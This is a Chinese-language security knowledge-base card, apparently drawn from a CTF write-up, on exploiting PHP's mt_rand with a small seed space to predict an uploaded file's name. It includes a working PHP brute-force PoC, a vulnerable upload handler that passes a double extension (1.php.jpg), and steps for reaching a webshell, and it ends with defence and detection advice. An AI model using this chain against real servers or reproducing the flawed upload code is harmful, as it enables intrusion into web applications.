---
id: crypto-prng-php-mt-rand-small-seed-upload-filename-bruteforce
title: PHP mt_rand 小种子空间爆破上传文件名：mt_srand 种子仅 0~10000，枚举种子复算第二个 mt_rand 得到 <随机>_<原文件名> 前缀并 HTTP 探测落地文件
type: scenario
domain: crypto
path: crypto/prng
technique: php-mt-rand-small-seed-upload-filename-bruteforce
tags:
- prng
- mt19937
- php
- mt-rand
- mt-srand
- seed-bruteforce
- upload
- filename
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1410
  verified_at: '2026-12-20T06:47:15+08:00'
  notes: 已对照原文全文与截图核对：mt_srand((time() % rand(1,100000)%rand(1000,9000)))、echo mt_rand()、文件名 '/var/www/html/web1/upload/'.mt_rand().'_'.$_FILES['file']['name'] 与原文源码一致；扩展名数组('gif','jpg','png')+end(explode('.'))、getimagesize 返回值未校验、1.php.jpg 可解析均与原文一致；种子 0~10000 为原文作者 echo 估计值，卡片已注明；枚举种子复算第二个 mt_rand 拼 <prefix>_<原文件名> 并 HTTP 探测的爆破思路与原文脚本一致（原文脚本 =1,=10000、非 404 即命中）；原文未给受影响版本，未设 affected_versions
url: /docs/crypto/prng/crypto-prng-php-mt-rand-small-seed-upload-filename-bruteforce/
draft: false
kb_aliases:
- mt_rand 文件名爆破
- mt_srand 种子枚举
- PHP 上传文件名预测
- mt_rand 预测文件名
- 种子 0~10000 爆破
- mt_rand 随机前缀
---

## 一句话结论

上传点用 `mt_srand((time() % rand(1,100000) % rand(1000,9000)));` 播种（种子落在 0~10000 的小范围），页面 `echo mt_rand();` 后又用第二次 `mt_rand()` 拼出保存文件名（`'/var/www/html/web1/upload/'.mt_rand().'_'.$_FILES['file']['name']`）且上传无回显时：在本机用 PHP 枚举种子 0~10000，对每个种子 `mt_srand($seed); mt_rand(); $prefix = mt_rand();` 复算出候选文件名 `<prefix>_<原文件名>`，HTTP 探测 `upload/<prefix>_1.php.jpg` 即可定位刚上传的 webshell。

## 原理

- **mt_rand 是确定性 PRNG**：PHP 的 `mt_rand()` 基于 MT19937，同一种子、同一调用序列输出完全一致；只要种子空间足够小，就能枚举全部候选输出。
- **种子空间被压到 0~10000**：`mt_srand((time() % rand(1,100000) % rand(1000,9000)));`——`time() % rand(1,100000)` 结果范围很小，再 `% rand(1000,9000)` 后种子值约在 0~9000/10000（原文 echo 观察估计为 0~10000）。虽然每次请求种子不同，但空间极小。
- **调用次数已知**：播种后先 `echo mt_rand();`（第 1 次调用，页面回显随机数），随后 `$filename = '/var/www/html/web1/upload/'.mt_rand().'_'.$_FILES['file']['name'];`（第 2 次调用作文件名前缀）。
- **枚举+探测**：本地 PHP 脚本 `for ($seed=1..10000) { mt_srand($seed); mt_rand(); $prefix = mt_rand(); }` 得到每个种子的候选前缀，拼 `$prefix.'_1.php.jpg'` 请求 `http://target/upload/<filename>`，非 404 即命中落地文件。原文提示同一文件可多次上传以缩短/降低爆破耗时。
- **上传校验的配合缺陷**：
  - `$type = array('gif','jpg','png'); $extension = end(explode('.', $_FILES['file']['name'])); if (in_array($extension, $type))` 只看最后一个点后的扩展名，`1.php.jpg` 的扩展名是 `jpg`，通过白名单；
  - `$check = getimagesize($_FILES['file']['tmp_name']);` 的返回值只用于 `echo 'File is an image - ' . $check['mime']`，没有校验 `$check` 是否有效，纯文本 PHP 代码也照常 `move_uploaded_file`；
  - 目标 Apache 把 `1.php.jpg` 解析为 PHP（多后缀解析配置），爆破出文件名后即可连接 webshell（`ls /`、`cat flag`）。
- **为什么是"盲"**：页面无回显文件名/路径，只显示 `echo mt_rand()` 的数字与 `File is an image -`，文件名只能靠 PRNG 预测。

## 触发条件

- 上传接口用 `mt_srand()` 小空间种子 + `mt_rand()` 生成保存文件名的一部分，且不返回保存路径。
- 种子范围可枚举（如时间取模后 0~10000）；能确定 `mt_rand()` 调用次数/顺序（源码可见）。
- 可上传多次/可控原文件名；扩展名白名单只取最后一段（如 `1.php.jpg`），`getimagesize` 返回值未被校验。
- Web 服务器把 `1.php.jpg` 这类多后缀文件当 PHP 解析（Apache 多扩展名配置）且上传目录可访问。

## 利用步骤

1. 审计上传源码：读 `mt_srand` 种子表达式与 `mt_rand()` 调用次数（第一次 `echo`，第二次拼文件名）、文件命名规则 `<prefix>_<原文件名>` 与保存目录。
2. 上传 `1.php.jpg`（内容为 PHP webshell）；记下页面显示的 `echo mt_rand()` 输出与 `File is an image -` 回显。
3. 写 PHP 脚本枚举种子 0~10000：`mt_srand($seed); mt_rand(); $prefix = mt_rand();` 拼 `<prefix>_1.php.jpg`，curl 请求 `http://target/upload/<filename>`，HTTP 200 即命中。
4. 访问该 URL（`1.php.jpg` 被 Apache 当 PHP 解析）用菜刀/webshell 连接，`ls /`、`cat flag` 读 flag。
5. 若页面回显的第一次 `mt_rand()` 值可用，也可先以「`mt_srand($seed); mt_rand() == 回显值`」比对锁定种子，再取下一次 `mt_rand()` 为前缀（文章脚本为直接按文件名探测）。

## PoC

```php
<?php
/* 上传时文件名为 1.php.jpg；枚举种子 0~10000，复算第二个 mt_rand 拼接文件名并探测 */
$url = 'http://target/upload/';
for ($seed = 1; $seed <= 10000; $seed++) {
    mt_srand($seed);
    mt_rand();                       // 第 1 次：对应源码中的 echo mt_rand()
    $prefix = mt_rand();             // 第 2 次：文件名前缀
    $filename = $prefix . '_1.php.jpg';
    $code = curl_get($url . $filename);
    if ($code != 404) { echo "got: " . $filename . " (HTTP $code)\n"; exit; }
}

function curl_get($u) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $u);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_HEADER, 1);
    $r = curl_exec($ch);
    $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    return $code;
}
```

```php
// 题目上传/命名逻辑（节选）
$type = array('gif','jpg','png');
mt_srand((time() % rand(1,100000) % rand(1000,9000)));
echo mt_rand();
if (isset($_POST['submit'])) {
    $check = getimagesize($_FILES['file']['tmp_name']);        // 返回值未校验
    @$extension = end(explode('.', $_FILES['file']['name']));   // 只取最后一段扩展名
    if (in_array($extension, $type)) {
        echo 'File is an image - ' . $check['mime'];
        $filename = '/var/www/html/web1/upload/'.mt_rand().'_'.$_FILES['file']['name'];
        move_uploaded_file($_FILES['file']['tmp_name'], $filename);
    }
}
```

## 变体与关联

- **同源 mt_rand 预测卡**：`crypto-prng-php-mt-srand-time-prefix-seed-prediction`（`time()` 前 7 位作种子的校验值预测）、`ctf-web-php-mt-rand-coupon-seed-recovery-php-mt-seed`（php_mt_seed 反推券码种子）、`crypto-prng-dzzoffice-authkey-mt-seed-recovery-file-write-rce`（cookie 前缀反推 mt_rand 种子 → 文件写 RCE）、`web-generic-auth-emlog-authkey-mt-seed-cookie-forgery`。
- **无回显上传文件名爆破**（非 PRNG 思路）：`web-generic-file-upload-blind-timestamp-filename-bruteforce`（时间戳命名）、`web-generic-file-upload-date-md5-filename-size-path-prediction`。
- **上传校验/多后缀**：`web-generic-file-upload-*` 系列（扩展名白名单、Apache 多后缀、`getimagesize` 相关）。
- **变体**：种子范围更小/可读时可直接按 `echo mt_rand()` 比对锁定种子；若两次 `mt_rand()` 输出都能拿到（如随机数回显、其他字段），也能先瘦身种子候选。

## 检测与防御

- **防御**：文件名用 `random_bytes()`/`random_int()`（CSPRNG）或 UUID，不要用 `mt_rand()`/时间派生小种子；上传后不暴露可枚举路径或返回随机路径（防枚举需足够大随机空间）；扩展名校验用文件名 basename/白名单强匹配并校验内容真实类型（`getimagesize` 返回值必须判真+`is_uploaded_file`）；上传目录禁脚本执行。
- **检测**：上传接口页面回显大整数随机数（`echo mt_rand()` 泄露）；同一上传目录短时间大量 404 探测（文件名枚举）；`x.php.jpg` 等异常后缀访问。
- **响应**：检查上传目录异常文件并删除；按 webshell 事件处置。
